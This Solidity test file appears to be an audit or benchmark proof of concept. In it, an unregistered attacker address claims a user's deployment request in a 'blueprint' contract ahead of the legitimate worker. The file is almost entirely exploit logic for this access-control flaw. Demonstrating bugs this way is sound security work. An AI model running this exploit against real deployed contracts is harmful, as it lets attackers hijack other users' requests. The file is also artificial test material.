// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xB0B);
        address worker = address(0x1234567890123456789012345678901234567890);
        address attacker = address(0xA11CE);

        _attacker(attacker);

        // Legitimate worker registers a public key.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        // User creates two fresh deployment requests.
        vm.startPrank(user);
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal1", "url1");
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "url2");
        vm.stopPrank();

        // Probe before: legitimate worker claims request #1 successfully.
        vm.prank(worker);
        bool okBefore = _probe(
            "workerSubmitDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "worker should be able to claim request #1");

        // Attacker (unregistered) claims request #2.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe after: legitimate worker can no longer claim request #2.
        vm.prank(worker);
        bool okAfter = _probe(
            "workerSubmitDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "worker should be blocked from request #2 after attacker pickup");
    }
}
